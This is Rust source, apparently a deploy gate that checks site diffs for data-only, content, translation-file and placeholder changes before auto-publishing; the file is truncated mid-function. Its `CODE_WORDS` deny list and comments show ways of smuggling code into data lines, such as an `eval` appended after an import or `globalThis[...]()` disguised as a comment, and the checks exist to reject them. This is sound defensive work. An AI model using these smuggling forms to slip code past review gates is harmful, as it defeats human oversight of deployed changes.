/// 每段改动要么每行都是数据行（`line_ok`，照调用方原来的规矩），要么只动了字面量里的数据（见 literal_only_block）。.py 不用这条
fn literal_data_change(f: &FileDiff, line_ok: impl Fn(&str) -> bool) -> bool {
    !f.file.ends_with(".py") && !f.blocks.is_empty() && change_blocks(f).into_iter().all(|(r, a)| r.iter().chain(a).all(|l| line_ok(l)) || literal_only_block(r, a))
}

/// 内容数据文件：放在 data / content 目录下的 .ts / .js（很多 Astro 站把文章写成数据文件）。
/// 只有改动的每一行都是「字符串、对象字面量、本地数据模块的导入导出」时才算内容，见 `data_line`。
fn data_file(path: &str) -> bool {
    let p = path.trim_start_matches("./");
    let name = p.rsplit('/').next().unwrap_or(p);
    let first = p.split('/').next().unwrap_or("");
    let in_data = p.split('/').rev().skip(1).any(|seg| matches!(seg, "data" | "content" | "contents" | "posts" | "articles"));
    in_data
        && ["ts", "js", "mjs"].iter().any(|e| name.ends_with(&format!(".{e}")))
        && !name.ends_with(".d.ts")
        && !name.contains(".config.")
        && !matches!(first, ".github" | "worker" | "workers" | "functions" | "server" | "scripts" | "node_modules" | "cmd" | "internal" | "deploy" | "bin")
}

/// 内容目录里的 JSON（Go 站 embed 进二进制的 internal/site/content/guides.json 这类，文章的标题、段落、配图都在里面）：
/// JSON 不会执行，只改了数据行就按内容算——放在 internal/ 这类服务端目录里也一样。依赖清单、配置文件不算
fn content_json(path: &str) -> bool {
    let p = path.trim_start_matches("./");
    let name = p.rsplit('/').next().unwrap_or(p);
    let first = p.split('/').next().unwrap_or("");
    name.ends_with(".json")
        && !manifest_file(p)
        && p.split('/').rev().skip(1).any(|seg| matches!(seg, "data" | "content" | "contents" | "posts" | "articles"))
        && !matches!(first, ".github" | "node_modules" | "deploy")
}

/// 辅助脚本新加的多行反引号字符串（截图清单里每张图的 `js: \`…\``，截图时交给浏览器在要截的网页里执行）：
/// 对脚本本身是一段文字，折成空字符串 ""，里面的行按空行算；字符串里有 `${…}` 插值（脚本这边的代码）、
/// 开头或结尾不在这次连着新加的几行里，原样留着（照样按代码查）。只给构建和上线都不跑的辅助脚本用
fn fold_template_strings(f: &FileDiff) -> Vec<String> {
    let mut out = f.added.clone();
    let mut open: Option<(usize, usize)> = None; // （开头的行，开头反引号在这行的字节位置）
    for (n, line) in f.added.iter().enumerate() {
        if f.added_gaps.contains(&n) {
            open = None;
        }
        let mut quote: Option<char> = if open.is_some() { Some('`') } else { None };
        let mut it = line.char_indices().peekable();
        while let Some((j, c)) = it.next() {
            match quote {
                Some(_) if c == '\\' => {
                    it.next();
                }
                Some('`') if c == '$' && it.peek().is_some_and(|x| x.1 == '{') => {
                    // 插值：这一段不折
                    open = None;
                }
                Some(q) if c == q => {
                    quote = None;
                    if let Some((start, at)) = open.take() {
                        if start < n {
                            out[start] = format!("{}\"\"", &f.added[start][..at]);
                            for m in out.iter_mut().take(n).skip(start + 1) {
                                m.clear();
                            }
                            out[n] = line[j + 1..].to_string();
                        }
                    }
                }
                Some(_) => {}
                None if c == '/' && it.peek().is_some_and(|x| x.1 == '/') => break,
                None if matches!(c, '"' | '\'') => quote = Some(c),
                None if c == '`' => {
                    quote = Some('`');
                    open = Some((n, j));
                }
                None => {}
            }
        }
        if quote.is_some_and(|q| q != '`') {
            open = None;
        }
    }
    out
}

/// 去掉反引号字符串里只插一个变量名的 `${B}`（辅助脚本拼网址用的），插表达式、调用的原样留着。
/// 只给构建和上线都不跑的辅助脚本用：会上线的数据文件里插值照样算代码
fn drop_var_interp(line: &str) -> String {
    let mut out = String::new();
    let mut rest = line;
    while let Some(i) = rest.find("${") {
        out.push_str(&rest[..i]);
        let after = &rest[i + 2..];
        match after.find('}') {
            Some(n) if n > 0 && !after[..n].starts_with(|c: char| c.is_ascii_digit()) && after[..n].chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '$') => rest = &after[n + 1..],
            _ => {
                out.push_str("${");
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

/// 翻译文件：放在 i18n / locales 这类目录里、文件名是语言代码（en.toml、active.zh-CN.toml、zh_Hans.yml、en-US.json）
fn locale_file(path: &str) -> bool {
    let p = path.trim_start_matches("./");
    let name = p.rsplit('/').next().unwrap_or(p);
    let first = p.split('/').next().unwrap_or("");
    if matches!(first, ".github" | "node_modules" | "deploy" | "migrations" | "scripts" | "bin" | "worker" | "workers" | "functions") {
        return false;
    }
    let Some((stem, ext)) = name.rsplit_once('.') else { return false };
    let lang = stem.rsplit('.').next().unwrap_or(stem);
    let mut parts = lang.split(['-', '_']);
    let head_ok = parts.next().is_some_and(|h| (2..=3).contains(&h.len()) && h.chars().all(|c| c.is_ascii_lowercase()));
    let lang_ok = head_ok && parts.all(|x| (2..=4).contains(&x.len()) && x.chars().all(|c| c.is_ascii_alphanumeric()));
    matches!(ext, "toml" | "yaml" | "yml" | "json")
        && lang_ok
        && p.split('/').rev().skip(1).any(|d| matches!(d.to_ascii_lowercase().as_str(), "i18n" | "l10n" | "locales" | "locale" | "lang" | "langs" | "translations" | "messages"))
}

/// 行首的一个字符串（"…" 或 '…'），返回（内容，剩下的部分）。三引号（多行字符串）不算。
fn quoted(s: &str) -> Option<(String, &str)> {
    let q = s.chars().next().filter(|c| *c == '"' || *c == '\'')?;
    if s.starts_with("\"\"\"") || s.starts_with("\'\'\'") {
        return None;
    }
    let mut out = String::new();
    let mut it = s.char_indices().skip(1);
    while let Some((i, c)) = it.next() {
        if c == '\\' && q == '"' {
            out.push(it.next()?.1);
        } else if c == q {
            return Some((out, &s[i + c.len_utf8()..]));
        } else {
            out.push(c);
        }
    }
    None
}

/// 「键 = …」/「键: …」的键：裸键（字母数字 _ -）或带引号的键，点分键（funding.title、a."b.c"）也算
fn locale_key(t: &str) -> Option<(String, &str)> {
    let (mut key, mut rest) = (String::new(), t);
    loop {
        if rest.starts_with('"') || rest.starts_with('\'') {
            let (k, r) = quoted(rest)?;
            key.push_str(&k);
            rest = r;
        } else {
            let n = rest.find(|c: char| !(c.is_alphanumeric() || c == '_' || c == '-')).unwrap_or(rest.len());
            if n == 0 {
                return None;
            }
            key.push_str(&rest[..n]);
            rest = &rest[n..];
        }
        match rest.trim_start().strip_prefix('.') {
            Some(r) => {
                key.push('.');
                rest = r.trim_start();
            }
            None => return Some((key, rest)),
        }
    }
}

/// 翻译文件里的一行：结构行（空行、注释、[分节]、下一层的开头、JSON 的括号）返回 Some(None)，
/// 「键 = 文字」返回 Some(Some((键, 文字)))；别的写法（数字、布尔、数组、多行字符串、YAML 锚点和标签）返回 None，按配置拦
fn locale_kv(file: &str, line: &str) -> Option<Option<(String, String)>> {
    let t = line.trim();
    if t.is_empty() {
        return Some(None);
    }
    let end_ok = |tail: &str| {
        let tail = tail.trim();
        tail.is_empty() || tail.starts_with('#')
    };
    match file.rsplit('.').next().unwrap_or("") {
        "toml" => {
            if t.starts_with('#') {
                return Some(None);
            }
            if t.starts_with('[') {
                let inner = t.trim_start_matches('[').trim_end_matches(']');
                return (t.ends_with(']') && !inner.is_empty() && inner.chars().all(|c| c.is_alphanumeric() || "_-. \"".contains(c))).then_some(None);
            }
            let (key, rest) = locale_key(t)?;
            let (val, tail) = quoted(rest.trim_start().strip_prefix('=')?.trim_start())?;
            end_ok(tail).then_some(Some((key, val)))
        }
        "yaml" | "yml" => {
            if t.starts_with('#') || t == "---" {
                return Some(None);
            }
            let (key, rest) = locale_key(t)?;
            let v = rest.trim_start().strip_prefix(':')?.trim();
            if v.is_empty() || v.starts_with('#') {
                return Some(None);
            }
            if v.starts_with('"') || v.starts_with('\'') {
                let (val, tail) = quoted(v)?;
                return end_ok(tail).then_some(Some((key, val)));
            }
            let plain = v.split(" #").next().unwrap_or(v).trim();
            let bad = plain.starts_with(|c: char| "!&*|>{[%@`-?:,".contains(c))
                || matches!(plain.to_ascii_lowercase().as_str(), "true" | "false" | "yes" | "no" | "on" | "off" | "null" | "~")
                || plain.parse::<f64>().is_ok();
            (!bad).then_some(Some((key, plain.to_string())))
        }
        "json" => {
            if matches!(t.trim_end_matches(','), "{" | "}") {
                return Some(None);
            }
            let (key, rest) = quoted(t)?;
            let rest = rest.trim_start().strip_prefix(':')?.trim();
            if rest == "{" {
                return Some(None);
            }
            let (val, tail) = quoted(rest)?;
            matches!(tail.trim(), "" | ",").then_some(Some((key, val)))
        }
        _ => None,
    }
}

/// 文字里的占位符：Go / C 的 %s %d %.2f %[1]s，模板的 {{ .Name }}，{name} / {0}；排好序方便比较
fn placeholders(s: &str) -> Vec<String> {
    let b: Vec<char> = s.chars().collect();
    let mut out: Vec<String> = Vec::new();
    let mut i = 0;
    while i < b.len() {
        if b[i] == '%' {
            if b.get(i + 1) == Some(&'%') {
                i += 2;
                continue;
            }
            let mut j = i + 1;
            while j < b.len() && (b[j].is_ascii_digit() || "-+#.[]*".contains(b[j])) {
                j += 1;
            }
            if j < b.len() && b[j].is_ascii_alphabetic() {
                out.push(b[i..=j].iter().collect());
                i = j + 1;
                continue;
            }
        } else if b[i] == '{' {
            let close = if b.get(i + 1) == Some(&'{') { "}}" } else { "}" };
            let rest: String = b[i..].iter().collect();
            if let Some(n) = rest.find(close) {
                let ph = &rest[..n + close.len()];
                let inner = ph.trim_matches(|c| c == '{' || c == '}').trim();
                if !inner.is_empty() && inner.chars().all(|c| c.is_alphanumeric() || "_. $|:".contains(c)) {
                    out.push(ph.split_whitespace().collect());
                    i += ph.chars().count();
                    continue;
                }
            }
        }
        i += 1;
    }
    out.sort();
    out
}

/// 翻译文件里会改坏页面的写法：同一个键的占位符变了（%s 少一个，页面上就是 %!s(MISSING)），
/// 或者条目被删了（模板里还在用的话，页面上露出键名或空白）
fn locale_problem(file: &str, f: &FileDiff, renamed: &[String], uses: &[(String, String)]) -> Option<String> {
    let kv = |ls: &[String]| -> Vec<(String, String)> { ls.iter().filter_map(|l| locale_kv(file, l).flatten()).collect() };
    let (old, new) = (kv(&f.removed), kv(&f.added));
    let mut seen: Vec<&str> = Vec::new();
    for (k, _) in &old {
        if seen.contains(&k.as_str()) {
            continue;
        }
        seen.push(k);
        let was: Vec<&String> = old.iter().filter(|x| &x.0 == k).map(|x| &x.1).collect();
        let now: Vec<&String> = new.iter().filter(|x| &x.0 == k).map(|x| &x.1).collect();
        if now.len() < was.len() && !renamed.contains(k) {
            return Some(format!("删掉了翻译条目 {k}（模板里还在用的话，页面上会露出键名或空白）"));
        }
        for (a, b) in was.iter().zip(&now) {
            let (pa, pb) = (placeholders(a), placeholders(b));
            if pa != pb && !placeholders_supplied(k, &pa, &pb, uses) {
                let show = |p: &[String]| if p.is_empty() { "没有".to_string() } else { p.join(" ") };
                return Some(format!("{k} 的占位符从「{}」变成「{}」（对不上的话页面上会显示乱码）", show(&pa), show(&pb)));
            }
        }
    }
    None
}

/// 具名占位符 {pair}：名字是字母数字下划线、不全是数字。%s、{0}、{{ .Name }} 这类按位置 / 按模板数据填的不算
fn named_ph(p: &str) -> Option<&str> {
    let inner = p.strip_prefix('{')?.strip_suffix('}')?;
    let ok = !inner.is_empty() && inner.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') && !inner.chars().all(|c| c.is_ascii_digit());
    ok.then_some(inner)
}

/// 翻译文字的占位符变了，但只是具名占位符有增减、别的占位符没动（excxh：fund.title 从「{base} {n}」改成「{pair} … {top} {n}」，
/// 同一次改动里 build_pages.go 的 t.S("fund.title", "pair", pair, "top", …, "n", …) 跟着传了新值）：
/// 去掉的占位符不影响页面（传了不用）；新加的要在代码里用这个键的每一处都传了值，一处没传页面上就露出 {pair}。
/// 找不到用这个键的代码（键是拼出来的、模板里按结构体取值）照旧拦
fn placeholders_supplied(key: &str, old: &[String], new: &[String], uses: &[(String, String)]) -> bool {
    let split = |p: &[String]| -> (Vec<String>, Vec<String>) {
        let named = p.iter().filter_map(|x| named_ph(x).map(str::to_string)).collect();
        let other = p.iter().filter(|x| named_ph(x).is_none()).cloned().collect();
        (named, other)
    };
    let ((na, oa), (nb, ob)) = (split(old), split(new));
    if oa != ob {
        return false;
    }
    let gained: Vec<&String> = nb.iter().filter(|n| !na.contains(n)).collect();
    if gained.is_empty() {
        return true;
    }
    let calls: Vec<&str> = uses.iter().filter(|(k, _)| k == key).map(|(_, c)| c.as_str()).collect();
    !calls.is_empty() && calls.iter().all(|c| gained.iter().all(|g| passes_name(c, g)))
}

/// 代码文件里引用翻译键的每一处（写成 "key" / 'key' / `key`）：从键开始到这次调用的右括号为止（最多 600 字），
/// 用来查新加的具名占位符是不是每处都传了值。翻译文件本身不算
pub fn key_uses(file: &str, text: &str, key: &str) -> Vec<String> {
    if locale_file(file) || key.is_empty() {
        return Vec::new();
    }
    let mut out = Vec::new();
    for q in ['"', '\'', '`'] {
        let pat = format!("{q}{key}{q}");
        let mut from = 0;
        while let Some(i) = text[from..].find(&pat) {
            let start = from + i;
            let (mut depth, mut end, mut quote) = (0i32, text.len(), None::<char>);
            let mut it = text[start + pat.len()..].char_indices();
            while let Some((j, c)) = it.next() {
                let at = start + pat.len() + j;
                if j > 600 {
                    end = at;
                    break;
                }
                match (quote, c) {
                    (Some(_), '\\') => {
                        it.next();
                    }
                    (Some(qq), c) if c == qq => quote = None,
                    (Some(_), _) => {}
                    (None, '"' | '\'' | '`') => quote = Some(c),
                    (None, '(' | '[' | '{') => depth += 1,
                    (None, ')' | ']' | '}') => {
                        depth -= 1;
                        if depth < 0 {
                            end = at;
                            break;
                        }
                    }
                    _ => {}
                }
            }
            out.push(text[start..end].to_string());
            from = start + pat.len();
        }
    }
    out
}

/// 调用里有没有给 name 传值："name", 值（Go 的 t.S("k", "name", v)）、"name": 值 / name: 值 / name=值（对象、关键字参数）、
/// { a, name }（对象简写）。光出现个同名变量（"top", n）不算
fn passes_name(call: &str, name: &str) -> bool {
    let b: Vec<char> = call.chars().collect();
    let n: Vec<char> = name.chars().collect();
    let word = |c: char| c.is_alphanumeric() || c == '_' || c == '$';
    let skip = |mut j: usize| {
        while j < b.len() && b[j].is_whitespace() {
            j += 1;
        }
        j
    };
    let prev = |j: usize| b[..j].iter().rev().find(|c| !c.is_whitespace()).copied();
    let mut stack: Vec<char> = Vec::new();
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        if matches!(c, '"' | '\'' | '`') {
            let mut j = i + 1;
            while j < b.len() && b[j] != c {
                j += if b[j] == '\\' { 2 } else { 1 };
            }
            if i > 0 && j < b.len() && b[i + 1..j] == n[..] && matches!(b.get(skip(j + 1)), Some(',' | ':')) {
                return true;
            }
            i = j + 1;
            continue;
        }
        if word(c) && (i == 0 || !word(b[i - 1])) {
            let mut j = i;
            while j < b.len() && word(b[j]) {
                j += 1;
            }
            if b[i..j] == n[..] && prev(i) != Some('.') {
                let k = skip(j);
                let nx = b.get(k).copied();
                if nx == Some(':') || (nx == Some('=') && b.get(k + 1) != Some(&'=')) {
                    return true;
                }
                if stack.last() == Some(&'{') && matches!(prev(i), Some('{' | ',')) && matches!(nx, Some(',' | '}')) {
                    return true;
                }
            }
            i = j;
            continue;
        }
        match c {
            '(' | '[' | '{' => stack.push(c),
            ')' | ']' | '}' => {
                stack.pop();
            }
            _ => {}
        }
        i += 1;
    }
    false
}

/// 这次翻译文件里占位符变了的键（调用方据此到代码里找用这些键的地方，见 `key_uses`）
pub fn locale_placeholder_keys(diff: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for f in split_diff(diff).iter().filter(|f| !f.deleted && locale_file(&f.file)) {
        let kv = |ls: &[String]| -> Vec<(String, String)> { ls.iter().filter_map(|l| locale_kv(&f.file, l).flatten()).collect() };
        let (old, new) = (kv(&f.removed), kv(&f.added));
        for (k, a) in &old {
            if !out.contains(k) && new.iter().any(|(k2, b)| k2 == k && placeholders(a) != placeholders(b)) {
                out.push(k.clone());
            }
        }
    }
    out
}

/// 一行里双引号 / 反引号字符串的内容（处理 \" 和 \\ 转义）
fn quoted_strings(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        if c != '"' && c != '`' {
            continue;
        }
        let mut s = String::new();
        let mut closed = false;
        while let Some(d) = chars.next() {
            if d == '\\' && c == '"' {
                if let Some(e) = chars.next() {
                    s.push(e);
                }
            } else if d == c {
                closed = true;
                break;
            } else {
                s.push(d);
            }
        }
        if closed {
            out.push(s);
        }
    }
    out
}

/// 用原文当翻译键的站点（stocknas：locales/id.json 的键就是代码里的英文标题）改了代码里的英文原文：
/// 这次从代码文件里删掉、没再加回来的整句文字（带空格的才算，`x.tldr` 这类键名可能是拼出来用的）。
/// 翻译文件里同名的键跟着换成新原文是改名，不是「删了还在用的条目」；就算别处还用这句原文，缺翻译也只是显示英文原文
fn renamed_source_texts(files: &[FileDiff]) -> Vec<String> {
    let mut gone: Vec<String> = Vec::new();
    let mut kept: Vec<String> = Vec::new();
    for f in files.iter().filter(|f| !locale_file(&f.file)) {
        gone.extend(f.removed.iter().flat_map(|l| quoted_strings(l)).filter(|t| t.trim().contains(' ')));
        kept.extend(f.added.iter().flat_map(|l| quoted_strings(l)));
    }
    gone.retain(|t| !kept.contains(t));
    gone
}

/// 去掉一行里的字符串字面量，返回（剩下的代码部分，字符串内容）。模板字符串里有 `${`、
/// 或者是带标签的模板串（run`x`）返回 None（是代码）。
fn split_strings(line: &str) -> Option<(String, String)> {
    let (mut code, mut text) = (String::new(), String::new());
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\'' || c == '"' || c == '`' {
            // run`x`、obj.tag`x`：带标签的模板串是函数调用
            if c == '`' && code.trim_end().ends_with(|e: char| e.is_alphanumeric() || "_$)]".contains(e)) {
                return None;
            }
            let mut closed = false;
            while let Some(d) = chars.next() {
                if d == '\\' {
                    if let Some(e) = chars.next() {
                        text.push(e);
                    }
                } else if d == c {
                    closed = true;
                    break;
                } else if c == '`' && d == '$' && chars.peek() == Some(&'{') {
                    return None;
                } else {
                    text.push(d);
                }
            }
            if !closed && c != '`' {
                return None;
            }
            code.push_str("\"\"");
            text.push(' ');
        } else {
            code.push(c);
        }
    }
    Some((code, text))
}

/// `key: /正则/flags,`：数据里用来匹配文字的正则字面量（比如「哪些旧文提到了旧价格」）。
/// 正则体里不许有没转义的 `/`，结尾只许跟 flags 和逗号——这样 `/a/.test(fetch(x))` 之类的代码过不了。
fn regex_value(t: &str) -> bool {
    let Some((key, rest)) = t.split_once(':') else { return false };
    if key.trim().is_empty() || !key.trim().chars().all(|c| c.is_alphanumeric() || c == '_' || c == '$') {
        return false;
    }
    let Some(body) = rest.trim().strip_prefix('/') else { return false };
    let mut chars = body.chars();
    let mut in_class = false;
    let mut closed = false;
    let mut len = 0;
    while let Some(c) = chars.next() {
        match c {
            '\\' => {
                chars.next();
            }
            '[' => in_class = true,
            ']' => in_class = false,
            '/' if !in_class => {
                closed = true;
                break;
            }
            '\n' => return false,
            _ => {}
        }
        len += 1;
    }
    let tail: String = chars.collect();
    let tail = tail.trim().trim_end_matches(',').trim();
    closed && len > 0 && tail.chars().all(|c| "dgimsuvy".contains(c))
}

/// 这一行是不是纯数据：对象键、字符串、数字、括号逗号；或者从本地文件导入 / 导出一个数据常量、展开一个数组。
fn data_line(line: &str) -> bool {
    let t = line.trim();
    if t.is_empty() || t.starts_with("//") {
        return true;
    }
    // `* …` 多半是块注释里的一行，但 `* globalThis[...]()` 也是合法的乘法表达式（和上一行的数字接上）：
    // 带调用、下标、赋值、模板串的不算注释；`/* … */ 代码` 这种注释后面还有东西的也不算
    if t.starts_with('*') {
        // 去掉星号再看：有危险写法、或像 `[...](...)` / `(...)(...)` 这种调用的才不算注释
        let body = t.trim_start_matches('*').trim();
        return risky_code(body).is_none() && !body.contains("](") && !body.contains(")(") && !body.contains("['") && !body.contains("[\"");
    }
    if let Some(rest) = t.strip_prefix("/*") {
        return rest.split_once("*/").is_none_or(|(_, after)| after.trim().is_empty());
    }
    if regex_value(t) {
        return true;
    }
    let Some((code, _)) = split_strings(t) else { return false };
    let code = code.trim();
    // import { a, b } from './x'; / import type { T } from './x';（只许本地相对路径）
    if let Some(rest) = code.strip_prefix("import ") {
        let from_local = t.contains("from './") || t.contains("from \"./");
        let names = rest.trim_start_matches("type ").trim();
        // 同一行不能再跟别的语句（`import {a} from './x'; eval(...)`）
        let body = code.trim_end_matches(';').trim();
        return from_local && !body.contains(';') && !body.contains('(') && names.starts_with('{') && names.split('}').next().is_some_and(|n| n.chars().all(|c| c.is_alphanumeric() || "_$, {".contains(c)));
    }
    // export const xxx: Type[] = [ / const xxx = {（模块内的数据常量）
    if let Some(rest) = code.strip_prefix("export const ").or_else(|| code.strip_prefix("const ")) {
        let Some((lhs, rhs)) = rest.split_once('=') else { return false };
        let ok_lhs = lhs.trim().chars().all(|c| c.is_alphanumeric() || "_$:[]<> ".contains(c));
        // 一行写完的常量对象 / 数组（dzpto 的来源条目 `const OKX_FUNDING = { title: "…", url: "…" };`）：右边照数据行的规矩查
        let rhs = rhs.trim();
        // 一个字符串常量（dzpto 文章模块开头的 `const description = "…";`，下面对象里再用简写 `description,` 引用）也是数据
        return ok_lhs && (matches!(rhs, "[" | "{" | "[];" | "{};" | "\"\"" | "\"\";") || (rhs.starts_with(['{', '[']) && literal_code(rhs)));
    }
    literal_code(code)
}

/// 去掉字符串之后剩下的部分只有对象键、括号、逗号和 true / false / null / 常量名：没有调用、赋值、箭头函数、模板串
fn literal_code(code: &str) -> bool {
    if code.contains("=>") || code.contains('(') || code.contains('=') || code.contains('`') {
        return false;
    }
    // `?` `|`：类型声明里的可选字段和联合类型（seoTitle?: string; / kind: 'a' | 'b';），没有运行时效果
    if !code.chars().all(|c| c.is_alphanumeric() || "_$\"{}[],:;. -+?|".contains(c)) {
        return false;
    }
    // 剩下的标识符只能是对象键或 true / false / null / 展开的数组名
    const CODE_WORDS: &[&str] = &["function", "return", "await", "async", "new", "eval", "require", "process", "import", "export", "fetch", "window", "document", "globalThis", "class", "if", "for", "while", "delete", "throw"];
    !code.split(|c: char| !(c.is_alphanumeric() || c == '_' || c == '$')).any(|w| CODE_WORDS.contains(&w))
}

/// 混在 TS/JS 模块里的完整新增文章常量。只调整行数，风险、链接和代码审核仍看原始差异。
/// 用 JSON 校验去掉字符串内容后的结构，拒绝调用、插值、变量引用和跨差异片段的对象。
fn added_article_lines(f: &FileDiff) -> usize {
    if f.new_file || ![".ts", ".js", ".mjs"].iter().any(|ext| f.file.ends_with(ext)) {
        return 0;
    }
    let mut start = None;
    let mut json = String::new();
    let mut text_lines = 0;
    let mut total = 0;
    for (i, line) in f.added.iter().enumerate() {
        if f.added_gaps.binary_search(&i).is_ok() {
            start = None;
        }
        let t = line.trim();
        if let Some(lhs) = t.strip_prefix("export ").unwrap_or(t).strip_prefix("const ").and_then(|s| s.strip_suffix("= {")) {
            start = lhs.chars().all(|c| c.is_ascii_alphanumeric() || "_$ :".contains(c)).then_some(i);
            json.clear();
            text_lines = 0;
            json.push('{');
            continue;
        }
        let Some(first) = start else { continue };
        if t.is_empty() { continue }
        let Some((code, text)) = split_strings(t).filter(|_| !t.contains('`')) else {
            start = None;
            continue;
        };
        if !text.trim().is_empty() { text_lines += 1; }
        let end = t == "};";
        for token in code.strip_suffix(';').unwrap_or(&code).split_whitespace() {
            for c in token.chars() {
                if matches!(c, '}' | ']') && json.ends_with(',') { json.pop(); }
                if c == ':' {
                    let key = json.rfind(['{', ',']).map_or(0, |n| n + 1);
                    if !json[key..].is_empty() && json[key..].chars().all(|k| k.is_ascii_alphanumeric() || k == '_') {
                        json.insert(key, '"');
                        json.push('"');
                    }
                }
                json.push(c);
            }
        }
        if end {
            start = None;
            // 只有少量标签的大型配置或数字表不按文章计。
            if text_lines * 3 >= i - first + 1 && json.contains("\"title\":") && json.contains("\"description\":")
                && serde_json::from_str::<serde_json::Value>(&json).is_ok_and(|v| v.is_object()) {
                total += i - first + 1;
            }
        }
    }
    total.min(f.added.len().saturating_sub(f.removed.len()))
}

/// 自动上线时，单次改动已有文件的行数上限（「放开」档另有一个宽一些的，方案里可以自己设，见 max_changed_lines）；新内容文件按新内容规则和正文下限判断，另有一个整体上限。
const MAX_CHANGED_LINES: usize = 400;
const MAX_CHANGED_LINES_OPEN: usize = 1500;
const MAX_NEW_FILE_LINES: usize = 3000;

/// 老的调用方式（测试里用）：按代码改动设置推等级——留给你确认＝稳妥，其它＝标准；只返回原因文字。
#[cfg(test)]
pub fn managed_verdict(diff: &str, allow_new_content: bool, min_page: usize, code: &str, content_code: &[String]) -> Vec<String> {
    let tier = if code == "review" { "strict" } else { "standard" };
    verdict(diff, &Rules { tier, code, allow: &[], new_content: allow_new_content, min_page, content_code, known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None }).into_iter().map(|b| b.text).collect()
}

/// sitemap 条目里的一行：<url> 块里的标签（网址、更新时间、频率、优先级、多语言和图片链接）或空行。
/// 上线判定 / 验收规则的版本：改了 verdict、classify、线上验收的判断（放宽或收紧）就加 1。
/// 等你确认的条目记着当时用的版本，旧版本判出来的会被调度按新规则自动重判一次（site_runner 调度里）。
pub const RULES_V: u32 = 54;

/// 内容技能取进工作区的线上文档（`.pilot/content/*.json`，见 content_skill）
pub fn content_doc(file: &str) -> bool {
    file.starts_with(".pilot/content/") && file.ends_with(".json")
}

/// 线上文档的改动能不能自动试运行、写入：只改了文档（Pilot 自己的 .pilot/ 记录除外，没动站点代码），
/// 方案的拦截等级不是「稳妥」。能的话 content_api 不算拦截原因，文档照常过别的规则
pub fn content_auto(diff: &str, tier: &str) -> bool {
    let files = split_diff(diff);
    tier != "strict" && files.iter().any(|f| !f.deleted && content_doc(&f.file)) && files.iter().all(|f| f.file.starts_with(".pilot/") && !(f.deleted && content_doc(&f.file)))
}

/// 线上文档里一改页面就换地方或消失的字段：路径、slug、规范网址、语言、翻译组；status 改成 published 以外、robots 加了 noindex。
/// 文档是 `get` 存下的 JSON，一行一个顶层字段（`  "path": "/zh/posts/x/",`）
fn doc_key_change(removed: &[String], added: &[String]) -> Option<&'static str> {
    let val = |lines: &[String], key: &str| lines.iter().find_map(|l| l.trim().strip_prefix(&format!("\"{key}\":")).map(|v| v.trim().trim_end_matches(',').trim().to_string()));
    // 网址的路径部分（去掉引号、协议和域名）
    let url_path = |v: &str| {
        let v = v.trim_matches('"');
        match v.split_once("://") {
            Some((_, rest)) => rest.find('/').map(|i| rest[i..].to_string()).unwrap_or_else(|| "/".into()),
            None => v.to_string(),
        }
    };
    // 取文档时它在线上的网址（新取出来的文档才有这一行变动）
    let source = val(added, "source_url").map(|u| url_path(&u));
    for key in ["path", "slug", "canonical_url", "lang", "translation_group", "status", "robots"] {
        let (old, new) = (val(removed, key), val(added, key));
        if old.is_none() && new.is_none() || old == new {
            continue;
        }
        let fresh = old.is_none();
        let new = new.unwrap_or_default();
        let fine = match key {
            "status" => new == "\"published\"",
            "robots" => !new.to_lowercase().contains("noindex"),
            // 这次新取出来改的文档（以前没有这个键）：没有旧网址可失效。网址要和取文档时线上的网址一样（不是借新文件把页面挪走），
            // 没有 source_url 的是新写的页面
            "path" | "canonical_url" if fresh => source.as_ref().is_none_or(|s| url_path(&new) == *s),
            _ if fresh => true,
            _ => false,
        };
        if !fine {
            return Some(key);
        }
    }
    None
}

/// 线上文档（JSON）给质检的标题和正文：title 当标题，description、lead 带字段名，body_html 去掉标签按段落分行
fn doc_prose(src: &str, max_chars: usize) -> Option<(String, String)> {
    let v: serde_json::Value = serde_json::from_str(src).ok()?;
    let html = v.get("body_html")?.as_str()?;
    let title = v.get("title").and_then(|t| t.as_str()).unwrap_or_default().to_string();
    let mut body = String::new();
    for k in ["description", "lead"] {
        if let Some(t) = v.get(k).and_then(|t| t.as_str()).filter(|t| !t.trim().is_empty()) {
            body.push_str(&format!("{k}: {}\n", t.trim()));
        }
    }
    let mut html = html.to_string();
    for b in ["</p>", "</h1>", "</h2>", "</h3>", "</h4>", "</li>", "</tr>", "<br>", "<br/>", "<br />", "</td>", "</th>", "</figcaption>", "</blockquote>"] {
        html = html.replace(b, &format!("{b}\n"));
    }
    for line in prose_of(&html).lines().map(str::trim).filter(|l| !l.is_empty()) {
        body.push_str(line);
        body.push('\n');
    }
    Some((title, body.chars().take(max_chars).collect()))
}

/// 全托管的自动上线判定：返回不能自动上线的原因（空＝可以）。方案放行的类型（`Rules::lets`）不算在里面。
pub fn verdict(diff: &str, rules: &Rules) -> Vec<Block> {
    let code = rules.code;
    let mut reasons: Vec<Block> = Vec::new();
    // 模板站新页面的正文有一部分写在同一次改动的代码文件里（Go 的 austrac_en.go 这类）：算字数时一起算
    let code_parts = code_prose_units(diff);
    // 正文在线上数据库里的站点（content_skill）：改的是取出来的文档 JSON，合并上线不会改变线上内容，要用内容技能写入。
    // 这条 content_api 一直带着，是条目的标记（卡片上出「试运行」「写入线上」，合并时挡住）。只改了文档、方案不是「稳妥」时
    // 调用方把它从拦截原因里拿掉（见 content_auto），文档照下面的规则判（推荐链接、内部说明、改网址 / 下架、质检），
    // 都过了就自动试运行、写入、验收，验收没过把原文写回去
    let docs: Vec<String> = split_diff(diff).into_iter().filter(|f| !f.deleted && content_doc(&f.file)).map(|f| f.file).collect();
    if !docs.is_empty() {
        reasons.push(ask("content_api", format!("{}：改的是线上数据库里的正文，上线不会改变线上内容；要你在卡片上「试运行」通过后「写入线上」", docs.join("、"))));
    }
    let content_ext = ["md", "mdx", "markdown", "html", "htm", "tmpl", "gohtml", "astro", "njk", "liquid", "hbs", "vue", "svelte", "json", "svg", "xml", "png", "jpg", "jpeg", "webp", "avif"];
    let (mut changed, mut new_lines) = (0usize, 0usize);
    let (mut code_lines, mut code_files) = (0usize, 0usize);
